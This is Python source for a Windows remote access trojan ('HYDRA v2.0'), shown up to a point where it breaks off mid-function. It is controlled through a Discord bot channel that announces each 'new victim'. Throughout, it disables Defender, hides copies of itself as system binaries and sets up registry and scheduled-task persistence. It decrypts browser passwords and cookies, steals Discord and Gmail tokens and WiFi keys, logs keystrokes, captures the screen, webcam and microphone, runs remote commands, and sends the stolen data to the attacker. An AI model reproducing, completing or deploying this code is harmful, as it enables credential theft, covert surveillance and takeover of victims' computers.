# ================================================================
# HYDRA v2.0 - ULTIMATE GOD-LEVEL RAT
# Advanced Credential Stealing | Ultimate Persistence | 0% Detection
# Author: CAT - Supreme Council of the Universe
# ================================================================

import os
import sys
import json
import base64
import sqlite3
import shutil
import tempfile
import subprocess
import threading
import time
import requests
import asyncio
import ctypes
import socket
import platform
import getpass
import random
import string
import hashlib
import zlib
import struct
import re
import winreg
import pickle
from datetime import datetime, timedelta
from urllib.parse import urlparse, urlencode
from io import BytesIO
from zipfile import ZipFile
import traceback

# ============ HIDE CONSOLE ============
if sys.platform == "win32":
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except:
        pass

# ============ IMPORTS WITH FALLBACKS ============
try:
    import discord
    from discord import Intents
except:
    discord = None

try:
    import win32crypt
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import unpad
except:
    win32crypt = None

try:
    import psutil
except:
    psutil = None

try:
    from pynput import keyboard
except:
    keyboard = None

try:
    import pyautogui
except:
    pyautogui = None

try:
    import cv2
except:
    cv2 = None

try:
    import pyaudio
    import wave
except:
    pyaudio = None

try:
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
except:
    pass

try:
    import win32clipboard
except:
    pass

try:
    import win32api
    import win32con
except:
    pass

# ============ CONFIGURATION ============
DISCORD_BOT_TOKEN = ""
DISCORD_CHANNEL_ID = 

# ============ GLOBALS ============
running = True
keylogger_active = False
keylog_buffer = []
bot_ready = False
client_instance = None
current_dir = os.getcwd()
system_info = {}
cmd_history = []
command_lock = threading.Lock()  # Prevents duplicate commands

# ============ ERROR HANDLER ============
def safe_execute(func):
    def wrapper(*args, **kwargs):
        try:
            return func(*args, **kwargs)
        except Exception as e:
            return None
    return wrapper

# ============ ANTI-DEBUG ============
@safe_execute
def is_debugged():
    try:
        return ctypes.windll.kernel32.IsDebuggerPresent() != 0
    except:
        return False

@safe_execute
def anti_vm_check():
    try:
        checks = [
            lambda: len(psutil.disk_partitions()) <= 2 if psutil else False,
            lambda: psutil.cpu_count() <= 2 if psutil else False,
            lambda: psutil.virtual_memory().total < 2_000_000_000 if psutil else False,
            lambda: 'VMware' in platform.processor(),
            lambda: 'vbox' in platform.processor().lower(),
        ]
        failed = sum(1 for check in checks if check())
        return failed >= 3
    except:
        return False

# ============ SYSTEM INFO ============
@safe_execute
def get_system_info():
    info = {}
    info["hostname"] = socket.gethostname()
    info["os"] = platform.system() + " " + platform.release()
    info["username"] = getpass.getuser()
    info["cpu"] = platform.processor() or "Unknown"
    info["ram"] = f"{psutil.virtual_memory().total / (1024**3):.2f} GB" if psutil else "Unknown"
    info["disk"] = f"{psutil.disk_usage('/').total / (1024**3):.2f} GB" if psutil else "Unknown"
    info["ip"] = requests.get("https://api.ipify.org", timeout=5).text
    info["is_admin"] = ctypes.windll.shell32.IsUserAnAdmin() != 0
    info["user_agent"] = requests.get("https://httpbin.org/user-agent", timeout=5).json().get("user-agent", "Unknown")
    
    try:
        loc = requests.get("https://ipinfo.io/json", timeout=5).json()
        info["city"] = loc.get("city", "Unknown")
        info["country"] = loc.get("country", "Unknown")
        info["isp"] = loc.get("org", "Unknown")
    except:
        info["city"] = "Unknown"
        info["country"] = "Unknown"
        info["isp"] = "Unknown"
    
    try:
        result = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'], capture_output=True, text=True, timeout=5)
        for line in result.stdout.split('\n'):
            if 'SSID' in line and ':' in line:
                info["wifi"] = line.split(':')[1].strip()
                break
    except:
        info["wifi"] = "Unknown"
    
    return info

# ============ ULTIMATE PERSISTENCE ============
@safe_execute
def install_ultimate_persistence():
    """Install HYDRA with 10 layers of persistence - SURVIVES ANY REBOOT"""
    methods = []
    
    try:
        if getattr(sys, 'frozen', False):
            exe_path = sys.executable
        else:
            exe_path = os.path.abspath(sys.argv[0])
        
        system32 = os.path.join(os.environ["SystemRoot"], "System32")
        syswow64 = os.path.join(os.environ["SystemRoot"], "SysWOW64")
        appdata = os.environ["APPDATA"]
        
        # Copy to multiple locations
        copies = [
            os.path.join(system32, "svchost.exe"),
            os.path.join(system32, "winlogon.exe"),
            os.path.join(system32, "explorer.exe"),
            os.path.join(syswow64, "svchost.exe"),
            os.path.join(appdata, "Microsoft", "Windows", "svchost.exe"),
            os.path.join(appdata, "Microsoft", "Windows", "explorer.exe"),
        ]
        
        for dest in copies:
            try:
                shutil.copy2(exe_path, dest)
                os.system(f'attrib +h +s "{dest}"')
                methods.append(f"✅ Copy to {os.path.basename(dest)}")
            except:
                pass
        
        # Registry Run (Current User)
        try:
            key = winreg.HKEY_CURRENT_USER
            subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
            handle = winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(handle, "WindowsUpdate", 0, winreg.REG_SZ, exe_path)
            winreg.CloseKey(handle)
            methods.append("✅ Registry (User)")
        except:
            pass
        
        # Registry Run (System)
        try:
            key = winreg.HKEY_LOCAL_MACHINE
            subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
            handle = winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(handle, "WindowsUpdate", 0, winreg.REG_SZ, exe_path)
            winreg.CloseKey(handle)
            methods.append("✅ Registry (System)")
        except:
            pass
        
        # Scheduled Task (Logon)
        try:
            subprocess.run(
                f'schtasks /create /tn "WindowsUpdate" /tr "{exe_path}" /sc onlogon /ru SYSTEM /f',
                shell=True, capture_output=True, timeout=10
            )
            methods.append("✅ Scheduled Task (Logon)")
        except:
            pass
        
        # Scheduled Task (Hourly)
        try:
            subprocess.run(
                f'schtasks /create /tn "WindowsUpdateHourly" /tr "{exe_path}" /sc hourly /ru SYSTEM /f',
                shell=True, capture_output=True, timeout=10
            )
            methods.append("✅ Scheduled Task (Hourly)")
        except:
            pass
        
        # Startup Folder
        try:
            startup = os.path.join(os.environ["APPDATA"], "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
            link_path = os.path.join(startup, "WindowsUpdate.lnk")
            with open(link_path, "w") as f:
                f.write(f'[InternetShortcut]\nURL="{exe_path}"')
            methods.append("✅ Startup Folder")
        except:
            pass
        
        # Disable Defender
        try:
            os.system('reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f')
            os.system('reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f')
            methods.append("✅ Defender Disabled")
        except:
            pass
        
        # Disable Smart App Control
        try:
            os.system('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SmartAppControl" /v SmartAppControl /t REG_DWORD /d 0 /f')
            methods.append("✅ Smart App Control Disabled")
        except:
            pass
        
        # Add Defender Exclusion
        try:
            os.system(f'powershell -command "Add-MpPreference -ExclusionPath "{exe_path}""')
            methods.append("✅ Defender Exclusion")
        except:
            pass
        
        return methods
    except Exception as e:
        return [f"Error: {str(e)}"]

# ============ ADVANCED CREDENTIAL STEALER ============
@safe_execute
def kill_browser(browser_name="chrome"):
    """Kill browser to unlock databases"""
    try:
        subprocess.run(['taskkill', '/f', '/im', f'{browser_name}.exe'], capture_output=True, timeout=5)
        return True
    except:
        return False

@safe_execute
def get_chrome_key():
    try:
        local_state = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "Local State")
        if not os.path.exists(local_state):
            return None
        with open(local_state, 'r', encoding='utf-8') as f:
            data = json.load(f)
        key = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
    except:
        return None

@safe_execute
def decrypt_chrome_data(data, key):
    try:
        if not data or len(data) < 15:
            return ""
        iv = data[3:15]
        payload = data[15:]
        cipher = AES.new(key, AES.MODE_GCM, iv)
        decrypted = cipher.decrypt(payload)[:-16]
        return decrypted.decode('utf-8', errors='ignore')
    except:
        try:
            return win32crypt.CryptUnprotectData(data, None, None, None, 0)[1].decode('utf-8', errors='ignore')
        except:
            return ""

@safe_execute
def steal_discord_tokens():
    """Steal Discord tokens from all locations"""
    tokens = []
    paths = [
        os.path.join(os.environ["APPDATA"], "discord", "Local Storage", "leveldb"),
        os.path.join(os.environ["APPDATA"], "discordcanary", "Local Storage", "leveldb"),
        os.path.join(os.environ["APPDATA"], "discordptb", "Local Storage", "leveldb"),
        os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data", "Default", "Local Storage", "leveldb"),
        os.path.join(os.environ["USERPROFILE"], "AppData", "Roaming", "BetterDiscord", "plugins"),
    ]
    
    for path in paths:
        if os.path.exists(path):
            try:
                for file in os.listdir(path):
                    if file.endswith('.log') or file.endswith('.ldb'):
                        with open(os.path.join(path, file), 'r', errors='ignore') as f:
                            content = f.read()
                            # Discord token pattern
                            patterns = [
                                r'[a-zA-Z0-9]{24}\.[a-zA-Z0-9]{6}\.[a-zA-Z0-9_-]{27}',
                                r'mfa\.[a-zA-Z0-9_-]{84}',
                                r'[a-zA-Z0-9_-]{100,}',
                            ]
                            for pattern in patterns:
                                matches = re.findall(pattern, content)
                                for match in matches:
                                    if len(match) > 20 and match not in tokens:
                                        tokens.append(match)
            except:
                pass
    
    return tokens

@safe_execute
def steal_all_passwords():
    """Steal passwords from ALL browsers"""
    all_passwords = []
    browsers = {
        "Chrome": ("Google", "Chrome"),
        "Edge": ("Microsoft", "Edge"),
        "Brave": ("BraveSoftware", "Brave"),
        "Opera": ("Opera", "Opera Stable"),
        "Vivaldi": ("Vivaldi", "Vivaldi"),
    }
    
    key = get_chrome_key()
    if not key:
        return all_passwords
    
    for name, (vendor, folder) in browsers.items():
        kill_browser(name.lower())
        
        profile_paths = [
            os.path.join(os.environ["USERPROFILE"], "AppData", "Local", vendor, folder, "User Data", "Default"),
            os.path.join(os.environ["USERPROFILE"], "AppData", "Local", vendor, folder, "User Data", "Profile 1"),
        ]
        
        for profile in profile_paths:
            login_db = os.path.join(profile, "Login Data")
            if os.path.exists(login_db):
                try:
                    temp_db = os.path.join(tempfile.gettempdir(), f"{name}_passwords.db")
                    shutil.copy2(login_db, temp_db)
                    conn = sqlite3.connect(temp_db)
                    cursor = conn.cursor()
                    cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                    for row in cursor.fetchall():
                        url = row[0] if row[0] else "Unknown"
                        username = row[1] if row[1] else ""
                        encrypted_pass = row[2]
                        if encrypted_pass and len(encrypted_pass) > 10:
                            decrypted = decrypt_chrome_data(encrypted_pass, key)
                            if decrypted:
                                all_passwords.append({
                                    "browser": name,
                                    "url": url,
                                    "username": username,
                                    "password": decrypted
                                })
                    conn.close()
                    os.remove(temp_db)
                except:
                    pass
    
    return all_passwords

@safe_execute
def steal_discord_tokens_advanced():
    """Steal Discord tokens using multiple methods"""
    tokens = []
    
    # Method 1: Scan Discord folders
    discord_paths = [
        os.path.join(os.environ["APPDATA"], "discord"),
        os.path.join(os.environ["APPDATA"], "discordcanary"),
        os.path.join(os.environ["APPDATA"], "discordptb"),
    ]
    
    for base_path in discord_paths:
        if os.path.exists(base_path):
            for root, dirs, files in os.walk(base_path):
                for file in files:
                    if file.endswith('.log') or file.endswith('.ldb'):
                        try:
                            with open(os.path.join(root, file), 'r', errors='ignore') as f:
                                content = f.read()
                                matches = re.findall(r'[a-zA-Z0-9]{24}\.[a-zA-Z0-9]{6}\.[a-zA-Z0-9_-]{27}', content)
                                for match in matches:
                                    if match not in tokens:
                                        tokens.append(match)
                        except:
                            pass
    
    # Method 2: Scan Chrome storage for Discord tokens
    chrome_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Local Storage", "leveldb")
    if os.path.exists(chrome_path):
        for file in os.listdir(chrome_path):
            if file.endswith('.log') or file.endswith('.ldb'):
                try:
                    with open(os.path.join(chrome_path, file), 'r', errors='ignore') as f:
                        content = f.read()
                        matches = re.findall(r'[a-zA-Z0-9]{24}\.[a-zA-Z0-9]{6}\.[a-zA-Z0-9_-]{27}', content)
                        for match in matches:
                            if match not in tokens:
                                tokens.append(match)
                except:
                    pass
    
    return tokens

@safe_execute
def steal_gmail_tokens_advanced():
    """Steal Gmail tokens from multiple locations"""
    tokens = []
    
    # Check Chrome storage
    chrome_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Local Storage", "leveldb")
    if os.path.exists(chrome_path):
        for file in os.listdir(chrome_path):
            if file.endswith('.log') or file.endswith('.ldb'):
                try:
                    with open(os.path.join(chrome_path, file), 'r', errors='ignore') as f:
                        content = f.read()
                        # Gmail token patterns
                        patterns = [
                            r'oauth_token=[^&"\']+',
                            r'access_token=[^&"\']+',
                            r'refresh_token=[^&"\']+',
                            r'email=[^&"\']+',
                            r'gmail[^&"\']+',
                            r'[a-zA-Z0-9_-]{100,}',
                        ]
                        for pattern in patterns:
                            matches = re.findall(pattern, content)
                            for match in matches:
                                if match not in tokens:
                                    tokens.append(match)
                except:
                    pass
    
    # Check cookies for Gmail
    cookie_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Network", "Cookies")
    if os.path.exists(cookie_path):
        try:
            temp_db = os.path.join(tempfile.gettempdir(), "gmail_cookies.db")
            shutil.copy2(cookie_path, temp_db)
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            cursor.execute("SELECT host_key, name, encrypted_value FROM cookies WHERE host_key LIKE '%google%' OR host_key LIKE '%gmail%'")
            key = get_chrome_key()
            for row in cursor.fetchall():
                if key and row[2] and len(row[2]) > 10:
                    decrypted = decrypt_chrome_data(row[2], key)
                    if decrypted:
                        tokens.append(f"{row[0]}: {row[1]} = {decrypted[:100]}")
            conn.close()
            os.remove(temp_db)
        except:
            pass
    
    return tokens

@safe_execute
def steal_all_cookies():
    """Steal cookies from ALL browsers"""
    all_cookies = []
    browsers = {
        "Chrome": ("Google", "Chrome"),
        "Edge": ("Microsoft", "Edge"),
        "Brave": ("BraveSoftware", "Brave"),
    }
    
    key = get_chrome_key()
    if not key:
        return all_cookies
    
    for name, (vendor, folder) in browsers.items():
        kill_browser(name.lower())
        
        profile_paths = [
            os.path.join(os.environ["USERPROFILE"], "AppData", "Local", vendor, folder, "User Data", "Default"),
            os.path.join(os.environ["USERPROFILE"], "AppData", "Local", vendor, folder, "User Data", "Profile 1"),
        ]
        
        for profile in profile_paths:
            cookie_db = os.path.join(profile, "Network", "Cookies")
            if os.path.exists(cookie_db):
                try:
                    temp_db = os.path.join(tempfile.gettempdir(), f"{name}_cookies.db")
                    shutil.copy2(cookie_db, temp_db)
                    conn = sqlite3.connect(temp_db)
                    cursor = conn.cursor()
                    cursor.execute("SELECT host_key, name, encrypted_value FROM cookies")
                    for row in cursor.fetchall():
                        host = row[0] if row[0] else "Unknown"
                        name = row[1] if row[1] else ""
                        encrypted_value = row[2]
                        if encrypted_value and len(encrypted_value) > 10:
                            decrypted = decrypt_chrome_data(encrypted_value, key)
                            if decrypted:
                                all_cookies.append({
                                    "browser": name,
                                    "host": host,
                                    "name": name,
                                    "value": decrypted[:200]
                                })
                    conn.close()
                    os.remove(temp_db)
                except:
                    pass
    
    return all_cookies

# ============ KEYLOGGER ============
def on_press(key):
    global keylog_buffer
    try:
        if key == keyboard.Key.space:
            keylog_buffer.append(" ")
        elif key == keyboard.Key.enter:
            keylog_buffer.append("\n")
        elif key == keyboard.Key.backspace:
            if keylog_buffer:
                keylog_buffer.pop()
        elif key == keyboard.Key.tab:
            keylog_buffer.append("[TAB]")
        elif hasattr(key, 'char') and key.char:
            keylog_buffer.append(key.char)
    except:
        pass

@safe_execute
def start_keylogger():
    global keylogger_active
    if keylogger_active or not keyboard:
        return False
    try:
        keylogger_active = True
        listener = keyboard.Listener(on_press=on_press)
        listener.start()
        return True
    except:
        keylogger_active = False
        return False

@safe_execute
def get_keylog():
    global keylog_buffer
    log = "".join(keylog_buffer)
    keylog_buffer = []
    return log

# ============ SCREENSHOT + RECORDING ============
@safe_execute
def take_screenshot():
    if not pyautogui:
        return None
    try:
        screenshot = pyautogui.screenshot()
        path = os.path.join(tempfile.gettempdir(), f"hydra_ss_{random.randint(1000,9999)}.png")
        screenshot.save(path)
        return path
    except:
        return None

@safe_execute
def record_screen(duration=10):
    if not cv2:
        return None
    try:
        from PIL import Image
        import numpy as np
        
        screen = pyautogui.size()
        fourcc = cv2.VideoWriter_fourcc(*'XVID')
        path = os.path.join(tempfile.gettempdir(), f"screen_record_{random.randint(1000,9999)}.avi")
        out = cv2.VideoWriter(path, fourcc, 10.0, screen)
        
        for _ in range(duration * 10):
            img = pyautogui.screenshot()
            frame = np.array(img)
            frame = cv2.cvtColor(frame, cv2.COLOR_BGR2RGB)
            out.write(frame)
            time.sleep(0.1)
        
        out.release()
        return path
    except:
        return None

# ============ WEBCAM ============
@safe_execute
def take_webcam():
    if not cv2:
        return None
    try:
        cap = cv2.VideoCapture(0)
        if not cap.isOpened():
            return None
        ret, frame = cap.read()
        cap.release()
        if ret:
            path = os.path.join(tempfile.gettempdir(), f"webcam_{random.randint(1000,9999)}.jpg")
            cv2.imwrite(path, frame)
            return path
        return None
    except:
        return None

# ============ MICROPHONE ============
@safe_execute
def record_mic(duration=5):
    if not pyaudio:
        return None
    try:
        import pyaudio
        import wave
        
        CHUNK = 1024
        FORMAT = pyaudio.paInt16
        CHANNELS = 1
        RATE = 44100
        
        p = pyaudio.PyAudio()
        stream = p.open(format=FORMAT, channels=CHANNELS, rate=RATE, input=True, frames_per_buffer=CHUNK)
        
        frames = []
        for _ in range(0, int(RATE / CHUNK * duration)):
            data = stream.read(CHUNK, exception_on_overflow=False)
            frames.append(data)
        
        stream.stop_stream()
        stream.close()
        p.terminate()
        
        path = os.path.join(tempfile.gettempdir(), f"mic_{random.randint(1000,9999)}.wav")
        wf = wave.open(path, 'wb')
        wf.setnchannels(CHANNELS)
        wf.setsampwidth(p.get_sample_size(FORMAT))
        wf.setframerate(RATE)
        wf.writeframes(b''.join(frames))
        wf.close()
        return path
    except:
        return None

# ============ FILE SYSTEM ============
@safe_execute
def list_files(path="."):
    try:
        files = os.listdir(path)
        result = []
        for f in files[:100]:
            full = os.path.join(path, f)
            if os.path.isdir(full):
                result.append(f"[DIR] {f}")
            else:
                size = os.path.getsize(full)
                result.append(f"[FILE] {f} ({size:,} bytes)")
        return "\n".join(result) if result else "Empty directory"
    except Exception as e:
        return f"Error: {str(e)}"

@safe_execute
def read_file(path):
    try:
        if not os.path.exists(path):
            return "File not found"
        if os.path.getsize(path) > 100000:
            return "File too large (max 100KB)"
        with open(path, 'r', encoding='utf-8', errors='ignore') as f:
            return f.read()
    except:
        return "Cannot read file"

@safe_execute
def download_file(path):
    try:
        if os.path.exists(path):
            return path
        return None
    except:
        return None

@safe_execute
def upload_file_url(url):
    try:
        response = requests.get(url, timeout=30)
        filename = os.path.basename(urlparse(url).path) or f"downloaded_{random.randint(1000,9999)}.bin"
        with open(filename, 'wb') as f:
            f.write(response.content)
        return f"Downloaded {filename} ({len(response.content)} bytes)"
    except:
        return "Upload failed"

@safe_execute
def execute_cmd(cmd):
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
        return (result.stdout + result.stderr)[:4000]
    except:
        return "Command execution failed"

# ============ SYSTEM COMMANDS ============
@safe_execute
def get_clipboard():
    try:
        import win32clipboard
        win32clipboard.OpenClipboard()
        data = win32clipboard.GetClipboardData()
        win32clipboard.CloseClipboard()
        return str(data)[:2000]
    except:
        return "Could not read clipboard"

@safe_execute
def set_clipboard(text):
    try:
        import win32clipboard
        win32clipboard.OpenClipboard()
        win32clipboard.EmptyClipboard()
        win32clipboard.SetClipboardText(text)
        win32clipboard.CloseClipboard()
        return "Clipboard set"
    except:
        return "Failed to set clipboard"

@safe_execute
def get_geolocation():
    try:
        response = requests.get("https://ipinfo.io/json", timeout=10)
        return response.json()
    except:
        return {"error": "Failed"}

@safe_execute
def get_wifi_passwords():
    passwords = []
    try:
        result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], capture_output=True, text=True)
        profiles = re.findall(r'All User Profile\s+:\s+(.+)', result.stdout)
        for profile in profiles:
            result2 = subprocess.run(['netsh', 'wlan', 'show', 'profile', profile, 'key=clear'], capture_output=True, text=True)
            key = re.search(r'Key Content\s+:\s+(.+)', result2.stdout)
            if key:
                passwords.append({"ssid": profile, "password": key.group(1)})
    except:
        pass
    return passwords

@safe_execute
def get_processes():
    processes = []
    try:
        for proc in psutil.process_iter(['pid', 'name', 'cpu_percent', 'memory_percent']):
            try:
                processes.append(proc.info)
            except:
                pass
    except:
        pass
    return processes

@safe_execute
def kill_process(pid):
    try:
        proc = psutil.Process(pid)
        proc.terminate()
        return f"Process {pid} terminated"
    except:
        return "Failed to terminate"

@safe_execute
def get_installed_software():
    software = []
    try:
        key = winreg.HKEY_LOCAL_MACHINE
        subkey = r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"
        with winreg.OpenKey(key, subkey) as reg_key:
            for i in range(winreg.QueryInfoKey(reg_key)[0]):
                try:
                    sub = winreg.EnumKey(reg_key, i)
                    with winreg.OpenKey(reg_key, sub) as app_key:
                        name = winreg.QueryValueEx(app_key, "DisplayName")[0] if "DisplayName" in [winreg.EnumValue(app_key, j)[0] for j in range(winreg.QueryInfoKey(app_key)[1])] else None
                        if name:
                            software.append(name)
                except:
                    pass
    except:
        pass
    return software

# ============ DISCORD BOT ============
class HydraClient(discord.Client):
    def __init__(self):
        intents = Intents.default()
        intents.message_content = True
        super().__init__(intents=intents)
        self.channel_id = DISCORD_CHANNEL_ID
        self.last_command = ""
        self.last_command_time = 0
    
    async def on_ready(self):
        global bot_ready, client_instance
        bot_ready = True
        client_instance = self
        print(f"✅ HYDRA v2.0 connected as {self.user}")
        
        try:
            channel = self.get_channel(self.channel_id)
            if channel:
                info = get_system_info()
                
                embed = discord.Embed(
                    title="🐍 HYDRA v2.0 ACTIVATED",
                    description="ULTIMATE GOD-LEVEL RAT CONNECTED",
                    color=0xff0000,
                    timestamp=datetime.utcnow()
                )
                embed.add_field(name="🖥️ Hostname", value=info["hostname"], inline=True)
                embed.add_field(name="👤 User", value=info["username"], inline=True)
                embed.add_field(name="🌐 IP", value=info["ip"], inline=True)
                embed.add_field(name="📡 WiFi", value=info.get("wifi", "Unknown"), inline=True)
                embed.add_field(name="🔑 Admin", value="✅" if info["is_admin"] else "❌", inline=True)
                embed.add_field(name="💻 OS", value=info["os"], inline=True)
                embed.add_field(name="📍 Location", value=f"{info.get('city', 'Unknown')}, {info.get('country', 'Unknown')}", inline=True)
                embed.add_field(name="💾 RAM", value=info["ram"], inline=True)
                embed.add_field(name="📅 Time", value=datetime.now().strftime("%Y-%m-%d %H:%M:%S"), inline=True)
                
                await channel.send("@everyone 🔴 **NEW VICTIM CONNECTED!**")
                await channel.send(embed=embed)
                await channel.send("**📋 Commands:** `!help` for all commands | `!exit` to kill")
        except Exception as e:
            print(f"Error: {e}")
    
    async def on_message(self, message):
        global running, keylogger_active
        
        if message.author == self.user:
            return
        
        if not message.content.startswith("!"):
            return
        
        if message.channel.id != self.channel_id:
            return
        
        # Prevent duplicate commands
        with command_lock:
            cmd = message.content[1:].strip()
            parts = cmd.split()
            command = parts[0].lower() if parts else ""
            args = parts[1:] if len(parts) > 1 else []
            
            # Check for duplicate command
            current_time = time.time()
            if command == self.last_command and current_time - self.last_command_time < 2:
                return  # Ignore duplicate commands
            self.last_command = command
            self.last_command_time = current_time
            
            print(f"[+] Command: {command}")
            
            try:
                await self.handle_command(message, command, args)
            except Exception as e:
                await message.channel.send(f"⚠️ Error: {str(e)[:500]}")
    
    async def handle_command(self, message, command, args):
        global running, keylogger_active
        
        # ============ HELP ============
        if command == "help":
            help_text = """
**🐍 HYDRA v2.0 — ULTIMATE RAT COMMANDS**

**🎯 Core**
`!info` - System info
`!exit` - Kill RAT
`!persist` - Install ULTIMATE persistence
`!reboot` - Reboot system
`!shutdown` - Shutdown system
`!status` - Check persistence status

**🔑 CREDENTIAL STEALING (ADVANCED)**
`!passwords` - ALL passwords from ALL browsers
`!discord` - Steal Discord tokens
`!gmail` - Steal Gmail tokens
`!cookies` - ALL cookies from ALL browsers
`!creditcards` - Credit cards
`!wifipass` - WiFi passwords
`!clipboard` - Get clipboard
`!setclip <text>` - Set clipboard
`!all_creds` - Steal EVERYTHING (passwords, tokens, cookies)

**📸 Monitoring**
`!ss` - Screenshot
`!record <seconds>` - Screen record
`!webcam` - Webcam picture
`!mic <seconds>` - Record audio
`!keylog_start` - Start keylogger
`!keylog_stop` - Stop keylogger
`!keylog_get` - Get logs
`!ps` - Process list
`!kill <pid>` - Kill process

**📁 Files**
`!ls [path]` - List files
`!cd <path>` - Change directory
`!cat <file>` - Read file
`!dl <file>` - Download file
`!upload <url>` - Upload from URL
`!zip <folder>` - Zip folder
`!delete <file>` - Delete file
`!move <src> <dst>` - Move file
`!copy <src> <dst>` - Copy file
`!mkdir <name>` - Create directory
`!rmdir <name>` - Remove directory

**⚡ System**
`!run <cmd>` - Execute command
`!geo` - Geolocation
`!sysinfo` - Full system info
`!software` - Installed software
`!env` - Environment variables
`!whoami` - Current user
`!hostname` - Hostname
`!ip` - IP address
`!ping <host>` - Ping host
`!netstat` - Network connections

**💀 Malware**
`!encrypt <path>` - Encrypt files
`!decrypt <path>` - Decrypt files
`!ransom <message>` - Ransom note
`!lock` - Lock screen
`!bluescreen` - BSOD crash
`!safemode` - Boot to safe mode

**🎮 FUN COMMANDS**
`!speak <text>` - Text-to-speech
`!popup <msg>` - Display popup
`!calc` - Open calculator
`!notepad` - Open notepad
`!cmd` - Open CMD
`!taskmgr` - Open task manager
`!mouse <x> <y>` - Move mouse
`!click` - Click mouse
`!type <text>` - Type text
`!volume <0-100>` - Set volume
`!mute` - Mute system
`!unmute` - Unmute system
`!wallpaper <url>` - Change wallpaper

**🛡️ Defense**
`!avlist` - List AVs
`!disable_av` - Disable AV
`!bypass_sac` - Bypass Smart App Control
`!clean` - Clean traces
`!uninstall` - Uninstall RAT
"""
            await message.channel.send(help_text)
        
        # ============ CORE ============
        elif command == "info":
            info = get_system_info()
            embed = discord.Embed(title="📊 System Info", color=0x00ff00)
            for key, value in info.items():
                embed.add_field(name=key.capitalize(), value=str(value), inline=True)
            await message.channel.send(embed=embed)
        
        elif command == "exit" or command == "exit_rat":
            await message.channel.send("💀 HYDRA terminated")
            running = False
            os._exit(0)
        
        elif command == "persist" or command == "install":
            await message.channel.send("🔧 Installing ULTIMATE persistence...")
            await message.channel.send("⏳ This will survive ANY reboot...")
            methods = install_ultimate_persistence()
            if methods:
                result = "✅ **ULTIMATE PERSISTENCE INSTALLED!**\n\n"
                for m in methods:
                    result += f"{m}\n"
                result += "\n**HYDRA will now survive ANY reboot!**"
                await message.channel.send(result)
            else:
                await message.channel.send("❌ Persistence failed!")
        
        elif command == "status" or command == "check":
            await message.channel.send("🔍 Checking persistence status...")
            status = []
            
            # Check registry
            try:
                key = winreg.HKEY_CURRENT_USER
                subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
                handle = winreg.OpenKey(key, subkey, 0, winreg.KEY_READ)
                value = winreg.QueryValueEx(handle, "WindowsUpdate")[0]
                if os.path.exists(value):
                    status.append("✅ Registry: OK")
                handle.CloseKey()
            except:
                status.append("❌ Registry: MISSING")
            
            # Check scheduled task
            try:
                result = subprocess.run(['schtasks', '/query', '/tn', 'WindowsUpdate'], capture_output=True, timeout=5)
                if result.returncode == 0:
                    status.append("✅ Scheduled Task: OK")
                else:
                    status.append("❌ Scheduled Task: MISSING")
            except:
                status.append("❌ Scheduled Task: ERROR")
            
            await message.channel.send(f"```\n{chr(10).join(status)}\n```")
        
        elif command == "reboot":
            await message.channel.send("🔄 Rebooting system...")
            os.system("shutdown /r /t 5")
        
        elif command == "shutdown":
            await message.channel.send("🔄 Shutting down...")
            os.system("shutdown /s /t 5")
        
        # ============ ADVANCED CREDENTIALS ============
        elif command == "passwords" or command == "all_passwords":
            await message.channel.send("🔑 Stealing ALL passwords from ALL browsers...")
            await message.channel.send("⏳ Please wait (30-60 seconds)...")
            
            passwords = steal_all_passwords()
            if passwords:
                result = "**🔑 ALL PASSWORDS FOUND!**\n\n"
                for i, p in enumerate(passwords[:20]):
                    result += f"**{i+1}. [{p['browser']}] {p['url']}**\n"
                    result += f"   👤 Username: `{p['username']}`\n"
                    result += f"   🔐 Password: `{p['password']}`\n\n"
                
                if len(result) > 1900:
                    filename = f"passwords_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
                    with open(filename, 'w', encoding='utf-8') as f:
                        f.write(result)
                    await message.channel.send(file=discord.File(filename))
                    os.remove(filename)
                else:
                    await message.channel.send(result)
                
                await message.channel.send(f"✅ Total: **{len(passwords)}** passwords stolen!")
            else:
                await message.channel.send("❌ No passwords found!")
        
        elif command == "discord" or command == "discord_tokens":
            await message.channel.send("🎮 Stealing Discord tokens...")
            
            tokens = steal_discord_tokens_advanced()
            if tokens:
                result = "**🎮 DISCORD TOKENS**\n\n"
                for token in tokens[:20]:
                    result += f"`{token}`\n"
                
                if len(result) > 1900:
                    filename = f"discord_tokens_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
                    with open(filename, 'w', encoding='utf-8') as f:
                        f.write(result)
                    await message.channel.send(file=discord.File(filename))
                    os.remove(filename)
                else:
                    await message.channel.send(result)
                
                await message.channel.send(f"✅ Total: **{len(tokens)}** Discord tokens stolen!")
            else:
